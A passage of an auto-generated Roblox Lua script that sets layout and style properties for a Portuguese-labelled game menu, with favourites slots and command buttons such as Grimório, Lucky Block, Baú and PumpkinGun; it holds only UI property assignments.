Converted["_UITextSizeConstraint7"].Parent = Converted["_Tecla2"]

Converted["_Favorito4"].Font = Enum.Font.GothamBold
Converted["_Favorito4"].Text = ""
Converted["_Favorito4"].TextColor3 = Color3.fromRGB(250.00000029802322, 250.00000029802322, 252.00000017881393)
Converted["_Favorito4"].TextScaled = true
Converted["_Favorito4"].TextWrapped = true
Converted["_Favorito4"].BackgroundColor3 = Color3.fromRGB(23.000000528991222, 23.000000528991222, 27.000000290572643)
Converted["_Favorito4"].BorderSizePixel = 0
Converted["_Favorito4"].LayoutOrder = 4
Converted["_Favorito4"].Size = UDim2.new(1, 0, 1, 0)
Converted["_Favorito4"].ZIndex = 2
Converted["_Favorito4"].AutoLocalize = false
Converted["_Favorito4"].Name = "Favorito4"
Converted["_Favorito4"].Parent = Converted["_Lista"]

Converted["_Limite12"].MaxTextSize = 16
Converted["_Limite12"].Name = "Limite"
Converted["_Limite12"].Parent = Converted["_Favorito4"]

Converted["_Cantos3"].BottomLeftRadius = UDim.new(0.189999998, 0)
Converted["_Cantos3"].BottomRightRadius = UDim.new(0.189999998, 0)
Converted["_Cantos3"].CornerRadius = UDim.new(0.189999998, 0)
Converted["_Cantos3"].TopLeftRadius = UDim.new(0.189999998, 0)
Converted["_Cantos3"].TopRightRadius = UDim.new(0.189999998, 0)
Converted["_Cantos3"].Name = "Cantos"
Converted["_Cantos3"].Parent = Converted["_Favorito4"]

Converted["_Estrela3"].Font = Enum.Font.SourceSansBold
Converted["_Estrela3"].Text = "?"
Converted["_Estrela3"].TextColor3 = Color3.fromRGB(127.00000002980232, 128.0000075697899, 137.00000703334808)
Converted["_Estrela3"].TextScaled = true
Converted["_Estrela3"].TextWrapped = true
Converted["_Estrela3"].BackgroundTransparency = 1
Converted["_Estrela3"].BorderSizePixel = 0
Converted["_Estrela3"].Position = UDim2.new(0.0199999996, 0, 0.0799999982, 0)
Converted["_Estrela3"].Size = UDim2.new(0.180000007, 0, 0.839999974, 0)
Converted["_Estrela3"].ZIndex = 3
Converted["_Estrela3"].AutoLocalize = false
Converted["_Estrela3"].Name = "Estrela"
Converted["_Estrela3"].Parent = Converted["_Favorito4"]

Converted["_Limite13"].MaxTextSize = 22
Converted["_Limite13"].Name = "Limite"
Converted["_Limite13"].Parent = Converted["_Estrela3"]

Converted["_Titulo4"].Font = Enum.Font.GothamBold
Converted["_Titulo4"].Text = "Livre"
Converted["_Titulo4"].TextColor3 = Color3.fromRGB(150.0000062584877, 150.0000062584877, 160.00000566244125)
Converted["_Titulo4"].TextScaled = true
Converted["_Titulo4"].TextWrapped = true
Converted["_Titulo4"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo4"].BackgroundTransparency = 1
Converted["_Titulo4"].BorderSizePixel = 0
Converted["_Titulo4"].Position = UDim2.new(0.215000004, 0, 0.140000001, 0)
Converted["_Titulo4"].Size = UDim2.new(0.535000026, 0, 0.720000029, 0)
Converted["_Titulo4"].ZIndex = 3
Converted["_Titulo4"].AutoLocalize = false
Converted["_Titulo4"].Name = "Titulo"
Converted["_Titulo4"].Parent = Converted["_Favorito4"]

Converted["_Limite14"].MaxTextSize = 16
Converted["_Limite14"].Name = "Limite"
Converted["_Limite14"].Parent = Converted["_Titulo4"]

Converted["_Tecla3"].Font = Enum.Font.FredokaOne
Converted["_Tecla3"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Tecla3"].PlaceholderText = "—"
Converted["_Tecla3"].Text = ""
Converted["_Tecla3"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Tecla3"].TextScaled = true
Converted["_Tecla3"].TextSize = 15
Converted["_Tecla3"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Tecla3"].TextWrapped = true
Converted["_Tecla3"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Tecla3"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Tecla3"].BorderSizePixel = 0
Converted["_Tecla3"].Position = UDim2.new(0.763999999, 0, 0.170000002, 0)
Converted["_Tecla3"].Size = UDim2.new(0.209999993, 0, 0.660000026, 0)
Converted["_Tecla3"].Visible = false
Converted["_Tecla3"].ZIndex = 4
Converted["_Tecla3"].AutoLocalize = false
Converted["_Tecla3"].Name = "Tecla"
Converted["_Tecla3"].Parent = Converted["_Favorito4"]

Converted["_UICorner6"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner6"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner6"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner6"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner6"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner6"].Parent = Converted["_Tecla3"]

Converted["_UITextSizeConstraint8"].MaxTextSize = 16
Converted["_UITextSizeConstraint8"].Parent = Converted["_Tecla3"]

Converted["_animações"].BackgroundColor3 = Color3.fromRGB(170.0000050663948, 170.0000050663948, 170.0000050663948)
Converted["_animações"].BackgroundTransparency = 0.5
Converted["_animações"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_animações"].BorderSizePixel = 0
Converted["_animações"].Position = UDim2.new(0.31099999, 0, 0.167999998, 0)
Converted["_animações"].Size = UDim2.new(0.675999999, 0, 0.809000015, 0)
Converted["_animações"].Visible = false
Converted["_animações"].Name = "animações"
Converted["_animações"].Parent = Converted["_mainFrame"]

Converted["_UICorner7"].BottomLeftRadius = UDim.new(0, 9)
Converted["_UICorner7"].BottomRightRadius = UDim.new(0, 9)
Converted["_UICorner7"].CornerRadius = UDim.new(0, 9)
Converted["_UICorner7"].TopLeftRadius = UDim.new(0, 9)
Converted["_UICorner7"].TopRightRadius = UDim.new(0, 9)
Converted["_UICorner7"].Parent = Converted["_animações"]

Converted["_ScrollingFrame"].ScrollBarImageColor3 = Color3.fromRGB(0, 0, 0)
Converted["_ScrollingFrame"].ScrollBarThickness = 0
Converted["_ScrollingFrame"].Active = true
Converted["_ScrollingFrame"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_ScrollingFrame"].BackgroundTransparency = 1
Converted["_ScrollingFrame"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_ScrollingFrame"].BorderSizePixel = 0
Converted["_ScrollingFrame"].Position = UDim2.new(0, 0, -7.37125205e-08, 0)
Converted["_ScrollingFrame"].Size = UDim2.new(0.99000001, 0, 0.99000001, 0)
Converted["_ScrollingFrame"].Parent = Converted["_animações"]

Converted["_UIPadding"].PaddingBottom = UDim.new(0, 10)
Converted["_UIPadding"].PaddingLeft = UDim.new(0, 10)
Converted["_UIPadding"].PaddingRight = UDim.new(0, 10)
Converted["_UIPadding"].PaddingTop = UDim.new(0, 10)
Converted["_UIPadding"].Parent = Converted["_ScrollingFrame"]

Converted["_UIGridLayout"].CellPadding = UDim2.new(0.0199999996, 0, 0.00999999978, 0)
Converted["_UIGridLayout"].CellSize = UDim2.new(0.49000001, 0, 0.0500000007, 0)
Converted["_UIGridLayout"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_UIGridLayout"].Parent = Converted["_ScrollingFrame"]

Converted["_Jogos"].BackgroundColor3 = Color3.fromRGB(170.0000050663948, 170.0000050663948, 170.0000050663948)
Converted["_Jogos"].BackgroundTransparency = 0.800000011920929
Converted["_Jogos"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Jogos"].BorderSizePixel = 0
Converted["_Jogos"].Position = UDim2.new(0.31099999, 0, 0.167999998, 0)
Converted["_Jogos"].Size = UDim2.new(0.675999999, 0, 0.809000015, 0)
Converted["_Jogos"].Visible = false
Converted["_Jogos"].Name = "Jogos"
Converted["_Jogos"].Parent = Converted["_mainFrame"]

Converted["_UICorner8"].BottomLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner8"].BottomRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner8"].CornerRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner8"].TopLeftRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner8"].TopRightRadius = UDim.new(0.0199999996, 0)
Converted["_UICorner8"].Parent = Converted["_Jogos"]

Converted["_UIPadding1"].PaddingBottom = UDim.new(0.0219999999, 0)
Converted["_UIPadding1"].PaddingLeft = UDim.new(0.0219999999, 0)
Converted["_UIPadding1"].PaddingRight = UDim.new(0.0219999999, 0)
Converted["_UIPadding1"].PaddingTop = UDim.new(0.0219999999, 0)
Converted["_UIPadding1"].Parent = Converted["_Jogos"]

Converted["_RoVibes"].AutomaticCanvasSize = Enum.AutomaticSize.Y
Converted["_RoVibes"].CanvasSize = UDim2.new(0, 0, 0, 0)
Converted["_RoVibes"].ScrollBarImageColor3 = Color3.fromRGB(161.0000056028366, 167.00000524520874, 187.00000405311584)
Converted["_RoVibes"].ScrollBarImageTransparency = 0.15000000596046448
Converted["_RoVibes"].ScrollBarThickness = 5
Converted["_RoVibes"].ScrollingDirection = Enum.ScrollingDirection.Y
Converted["_RoVibes"].VerticalScrollBarInset = Enum.ScrollBarInset.Always
Converted["_RoVibes"].Active = true
Converted["_RoVibes"].BackgroundColor3 = Color3.fromRGB(0, 0, 0)
Converted["_RoVibes"].BackgroundTransparency = 1
Converted["_RoVibes"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_RoVibes"].BorderSizePixel = 0
Converted["_RoVibes"].LayoutOrder = 2
Converted["_RoVibes"].Position = UDim2.new(0, 0, 0.112000003, 0)
Converted["_RoVibes"].Size = UDim2.new(1, 0, 0.310000002, 0)
Converted["_RoVibes"].Name = "RoVibes"
Converted["_RoVibes"].Parent = Converted["_Jogos"]

Converted["_UICorner9"].BottomLeftRadius = UDim.new(0, 9)
Converted["_UICorner9"].BottomRightRadius = UDim.new(0, 9)
Converted["_UICorner9"].CornerRadius = UDim.new(0, 9)
Converted["_UICorner9"].TopLeftRadius = UDim.new(0, 9)
Converted["_UICorner9"].TopRightRadius = UDim.new(0, 9)
Converted["_UICorner9"].Parent = Converted["_RoVibes"]

Converted["_CmdGrimorio"].Font = Enum.Font.FredokaOne
Converted["_CmdGrimorio"].Text = ""
Converted["_CmdGrimorio"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdGrimorio"].TextScaled = true
Converted["_CmdGrimorio"].TextSize = 14
Converted["_CmdGrimorio"].TextWrapped = true
Converted["_CmdGrimorio"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdGrimorio"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdGrimorio"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdGrimorio"].BorderSizePixel = 0
Converted["_CmdGrimorio"].LayoutOrder = 17
Converted["_CmdGrimorio"].Position = UDim2.new(0.538863838, 0, 0.148967803, 0)
Converted["_CmdGrimorio"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_CmdGrimorio"].Name = "CmdGrimorio"
Converted["_CmdGrimorio"].Parent = Converted["_RoVibes"]

Converted["_UITextSizeConstraint9"].MaxTextSize = 20
Converted["_UITextSizeConstraint9"].Parent = Converted["_CmdGrimorio"]

Converted["_UICorner10"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner10"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner10"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner10"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner10"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner10"].Parent = Converted["_CmdGrimorio"]

Converted["_Titulo5"].Font = Enum.Font.FredokaOne
Converted["_Titulo5"].Text = "Grimório"
Converted["_Titulo5"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo5"].TextScaled = true
Converted["_Titulo5"].TextSize = 14
Converted["_Titulo5"].TextWrapped = true
Converted["_Titulo5"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo5"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo5"].BackgroundTransparency = 1
Converted["_Titulo5"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo5"].BorderSizePixel = 0
Converted["_Titulo5"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo5"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo5"].AutoLocalize = false
Converted["_Titulo5"].Name = "Titulo"
Converted["_Titulo5"].Parent = Converted["_CmdGrimorio"]

Converted["_UITextSizeConstraint10"].MaxTextSize = 17
Converted["_UITextSizeConstraint10"].Parent = Converted["_Titulo5"]

Converted["_Atalho"].Font = Enum.Font.FredokaOne
Converted["_Atalho"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho"].PlaceholderText = "—"
Converted["_Atalho"].Text = ""
Converted["_Atalho"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho"].TextScaled = true
Converted["_Atalho"].TextSize = 15
Converted["_Atalho"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho"].TextWrapped = true
Converted["_Atalho"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho"].BorderSizePixel = 0
Converted["_Atalho"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho"].ZIndex = 3
Converted["_Atalho"].AutoLocalize = false
Converted["_Atalho"].Name = "Atalho"
Converted["_Atalho"].Parent = Converted["_CmdGrimorio"]

Converted["_UICorner11"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner11"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner11"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner11"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner11"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner11"].Parent = Converted["_Atalho"]

Converted["_UITextSizeConstraint11"].MaxTextSize = 16
Converted["_UITextSizeConstraint11"].Parent = Converted["_Atalho"]

Converted["_UIStroke3"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke3"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke3"].Parent = Converted["_CmdGrimorio"]

Converted["_Favoritar"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar"].Text = "?"
Converted["_Favoritar"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar"].TextScaled = true
Converted["_Favoritar"].TextWrapped = true
Converted["_Favoritar"].BackgroundTransparency = 1
Converted["_Favoritar"].BorderSizePixel = 0
Converted["_Favoritar"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar"].ZIndex = 4
Converted["_Favoritar"].AutoLocalize = false
Converted["_Favoritar"].Name = "Favoritar"
Converted["_Favoritar"].Parent = Converted["_CmdGrimorio"]

Converted["_Limite15"].MaxTextSize = 24
Converted["_Limite15"].Name = "Limite"
Converted["_Limite15"].Parent = Converted["_Favoritar"]

Converted["_Executar"].Name = "Executar"
Converted["_Executar"].Parent = Converted["_CmdGrimorio"]

Converted["_UIGridLayout1"].CellPadding = UDim2.new(0.0219999999, 0, 0.0700000003, 0)
Converted["_UIGridLayout1"].CellSize = UDim2.new(0.486000001, 0, 0.460000008, 0)
Converted["_UIGridLayout1"].FillDirectionMaxCells = 2
Converted["_UIGridLayout1"].HorizontalAlignment = Enum.HorizontalAlignment.Center
Converted["_UIGridLayout1"].SortOrder = Enum.SortOrder.LayoutOrder
Converted["_UIGridLayout1"].Parent = Converted["_RoVibes"]

Converted["_UIPadding2"].Parent = Converted["_RoVibes"]

Converted["_CmdLuckyBlock"].Font = Enum.Font.FredokaOne
Converted["_CmdLuckyBlock"].Text = ""
Converted["_CmdLuckyBlock"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdLuckyBlock"].TextScaled = true
Converted["_CmdLuckyBlock"].TextSize = 14
Converted["_CmdLuckyBlock"].TextWrapped = true
Converted["_CmdLuckyBlock"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdLuckyBlock"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdLuckyBlock"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdLuckyBlock"].BorderSizePixel = 0
Converted["_CmdLuckyBlock"].LayoutOrder = 18
Converted["_CmdLuckyBlock"].Position = UDim2.new(0.538863838, 0, 0.148967803, 0)
Converted["_CmdLuckyBlock"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_CmdLuckyBlock"].Name = "CmdLuckyBlock"
Converted["_CmdLuckyBlock"].Parent = Converted["_RoVibes"]

Converted["_UITextSizeConstraint12"].MaxTextSize = 20
Converted["_UITextSizeConstraint12"].Parent = Converted["_CmdLuckyBlock"]

Converted["_UICorner12"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner12"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner12"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner12"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner12"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner12"].Parent = Converted["_CmdLuckyBlock"]

Converted["_Titulo6"].Font = Enum.Font.FredokaOne
Converted["_Titulo6"].Text = "Lucky Block"
Converted["_Titulo6"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo6"].TextScaled = true
Converted["_Titulo6"].TextSize = 14
Converted["_Titulo6"].TextWrapped = true
Converted["_Titulo6"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo6"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo6"].BackgroundTransparency = 1
Converted["_Titulo6"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo6"].BorderSizePixel = 0
Converted["_Titulo6"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo6"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo6"].AutoLocalize = false
Converted["_Titulo6"].Name = "Titulo"
Converted["_Titulo6"].Parent = Converted["_CmdLuckyBlock"]

Converted["_UITextSizeConstraint13"].MaxTextSize = 17
Converted["_UITextSizeConstraint13"].Parent = Converted["_Titulo6"]

Converted["_Atalho1"].Font = Enum.Font.FredokaOne
Converted["_Atalho1"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho1"].PlaceholderText = "—"
Converted["_Atalho1"].Text = ""
Converted["_Atalho1"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho1"].TextScaled = true
Converted["_Atalho1"].TextSize = 15
Converted["_Atalho1"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho1"].TextWrapped = true
Converted["_Atalho1"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho1"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho1"].BorderSizePixel = 0
Converted["_Atalho1"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho1"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho1"].ZIndex = 3
Converted["_Atalho1"].AutoLocalize = false
Converted["_Atalho1"].Name = "Atalho"
Converted["_Atalho1"].Parent = Converted["_CmdLuckyBlock"]

Converted["_UICorner13"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner13"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner13"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner13"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner13"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner13"].Parent = Converted["_Atalho1"]

Converted["_UITextSizeConstraint14"].MaxTextSize = 16
Converted["_UITextSizeConstraint14"].Parent = Converted["_Atalho1"]

Converted["_UIStroke4"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke4"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke4"].Parent = Converted["_CmdLuckyBlock"]

Converted["_Favoritar1"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar1"].Text = "?"
Converted["_Favoritar1"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar1"].TextScaled = true
Converted["_Favoritar1"].TextWrapped = true
Converted["_Favoritar1"].BackgroundTransparency = 1
Converted["_Favoritar1"].BorderSizePixel = 0
Converted["_Favoritar1"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar1"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar1"].ZIndex = 4
Converted["_Favoritar1"].AutoLocalize = false
Converted["_Favoritar1"].Name = "Favoritar"
Converted["_Favoritar1"].Parent = Converted["_CmdLuckyBlock"]

Converted["_Limite16"].MaxTextSize = 24
Converted["_Limite16"].Name = "Limite"
Converted["_Limite16"].Parent = Converted["_Favoritar1"]

Converted["_Executar1"].Name = "Executar"
Converted["_Executar1"].Parent = Converted["_CmdLuckyBlock"]

Converted["_CmdBau"].Font = Enum.Font.FredokaOne
Converted["_CmdBau"].Text = ""
Converted["_CmdBau"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdBau"].TextScaled = true
Converted["_CmdBau"].TextSize = 14
Converted["_CmdBau"].TextWrapped = true
Converted["_CmdBau"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdBau"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdBau"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdBau"].BorderSizePixel = 0
Converted["_CmdBau"].LayoutOrder = 19
Converted["_CmdBau"].Position = UDim2.new(0.538863838, 0, 0.148967803, 0)
Converted["_CmdBau"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_CmdBau"].Name = "CmdBau"
Converted["_CmdBau"].Parent = Converted["_RoVibes"]

Converted["_UITextSizeConstraint15"].MaxTextSize = 20
Converted["_UITextSizeConstraint15"].Parent = Converted["_CmdBau"]

Converted["_UICorner14"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner14"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner14"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner14"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner14"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner14"].Parent = Converted["_CmdBau"]

Converted["_Titulo7"].Font = Enum.Font.FredokaOne
Converted["_Titulo7"].Text = "Baú"
Converted["_Titulo7"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo7"].TextScaled = true
Converted["_Titulo7"].TextSize = 14
Converted["_Titulo7"].TextWrapped = true
Converted["_Titulo7"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo7"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo7"].BackgroundTransparency = 1
Converted["_Titulo7"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Titulo7"].BorderSizePixel = 0
Converted["_Titulo7"].Position = UDim2.new(0.0500000007, 0, 0.170000002, 0)
Converted["_Titulo7"].Size = UDim2.new(0.540000021, 0, 0.660000026, 0)
Converted["_Titulo7"].AutoLocalize = false
Converted["_Titulo7"].Name = "Titulo"
Converted["_Titulo7"].Parent = Converted["_CmdBau"]

Converted["_UITextSizeConstraint16"].MaxTextSize = 17
Converted["_UITextSizeConstraint16"].Parent = Converted["_Titulo7"]

Converted["_Atalho2"].Font = Enum.Font.FredokaOne
Converted["_Atalho2"].PlaceholderColor3 = Color3.fromRGB(186.0000041127205, 187.00000405311584, 195.0000035762787)
Converted["_Atalho2"].PlaceholderText = "—"
Converted["_Atalho2"].Text = ""
Converted["_Atalho2"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Atalho2"].TextScaled = true
Converted["_Atalho2"].TextSize = 15
Converted["_Atalho2"].TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Atalho2"].TextWrapped = true
Converted["_Atalho2"].BackgroundColor3 = Color3.fromRGB(43.00000123679638, 43.00000123679638, 49.00000087916851)
Converted["_Atalho2"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_Atalho2"].BorderSizePixel = 0
Converted["_Atalho2"].Position = UDim2.new(0.610000014, 0, 0.170000002, 0)
Converted["_Atalho2"].Size = UDim2.new(0.174999997, 0, 0.660000026, 0)
Converted["_Atalho2"].ZIndex = 3
Converted["_Atalho2"].AutoLocalize = false
Converted["_Atalho2"].Name = "Atalho"
Converted["_Atalho2"].Parent = Converted["_CmdBau"]

Converted["_UICorner15"].BottomLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner15"].BottomRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner15"].CornerRadius = UDim.new(0.219999999, 0)
Converted["_UICorner15"].TopLeftRadius = UDim.new(0.219999999, 0)
Converted["_UICorner15"].TopRightRadius = UDim.new(0.219999999, 0)
Converted["_UICorner15"].Parent = Converted["_Atalho2"]

Converted["_UITextSizeConstraint17"].MaxTextSize = 16
Converted["_UITextSizeConstraint17"].Parent = Converted["_Atalho2"]

Converted["_UIStroke5"].ApplyStrokeMode = Enum.ApplyStrokeMode.Border
Converted["_UIStroke5"].Color = Color3.fromRGB(86.00000247359276, 86.00000247359276, 93.00000205636024)
Converted["_UIStroke5"].Parent = Converted["_CmdBau"]

Converted["_Favoritar2"].Font = Enum.Font.SourceSansBold
Converted["_Favoritar2"].Text = "?"
Converted["_Favoritar2"].TextColor3 = Color3.fromRGB(184.00000423192978, 185.00000417232513, 196.00000351667404)
Converted["_Favoritar2"].TextScaled = true
Converted["_Favoritar2"].TextWrapped = true
Converted["_Favoritar2"].BackgroundTransparency = 1
Converted["_Favoritar2"].BorderSizePixel = 0
Converted["_Favoritar2"].Position = UDim2.new(0.795000017, 0, 0.0700000003, 0)
Converted["_Favoritar2"].Size = UDim2.new(0.195999995, 0, 0.860000014, 0)
Converted["_Favoritar2"].ZIndex = 4
Converted["_Favoritar2"].AutoLocalize = false
Converted["_Favoritar2"].Name = "Favoritar"
Converted["_Favoritar2"].Parent = Converted["_CmdBau"]

Converted["_Limite17"].MaxTextSize = 24
Converted["_Limite17"].Name = "Limite"
Converted["_Limite17"].Parent = Converted["_Favoritar2"]

Converted["_Executar2"].Name = "Executar"
Converted["_Executar2"].Parent = Converted["_CmdBau"]

Converted["_CmdPumpkin"].Font = Enum.Font.FredokaOne
Converted["_CmdPumpkin"].Text = ""
Converted["_CmdPumpkin"].TextColor3 = Color3.fromRGB(255, 255, 255)
Converted["_CmdPumpkin"].TextScaled = true
Converted["_CmdPumpkin"].TextSize = 14
Converted["_CmdPumpkin"].TextWrapped = true
Converted["_CmdPumpkin"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_CmdPumpkin"].BackgroundColor3 = Color3.fromRGB(12.000000234693289, 12.000000234693289, 14.000000115484)
Converted["_CmdPumpkin"].BorderColor3 = Color3.fromRGB(0, 0, 0)
Converted["_CmdPumpkin"].BorderSizePixel = 0
Converted["_CmdPumpkin"].LayoutOrder = 20
Converted["_CmdPumpkin"].Position = UDim2.new(0.538863838, 0, 0.148967803, 0)
Converted["_CmdPumpkin"].Size = UDim2.new(0.435777903, 0, 0.30375433, 0)
Converted["_CmdPumpkin"].Name = "CmdPumpkin"
Converted["_CmdPumpkin"].Parent = Converted["_RoVibes"]

Converted["_UITextSizeConstraint18"].MaxTextSize = 20
Converted["_UITextSizeConstraint18"].Parent = Converted["_CmdPumpkin"]

Converted["_UICorner16"].BottomLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner16"].BottomRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner16"].CornerRadius = UDim.new(0.170000002, 0)
Converted["_UICorner16"].TopLeftRadius = UDim.new(0.170000002, 0)
Converted["_UICorner16"].TopRightRadius = UDim.new(0.170000002, 0)
Converted["_UICorner16"].Parent = Converted["_CmdPumpkin"]

Converted["_Titulo8"].Font = Enum.Font.FredokaOne
Converted["_Titulo8"].Text = "PumpkinGun"
Converted["_Titulo8"].TextColor3 = Color3.fromRGB(245.00000059604645, 245.00000059604645, 248.0000004172325)
Converted["_Titulo8"].TextScaled = true
Converted["_Titulo8"].TextSize = 14
Converted["_Titulo8"].TextWrapped = true
Converted["_Titulo8"].TextXAlignment = Enum.TextXAlignment.Left
Converted["_Titulo8"].BackgroundColor3 = Color3.fromRGB(255, 255, 255)
Converted["_Titulo8"].BackgroundTransparency = 1
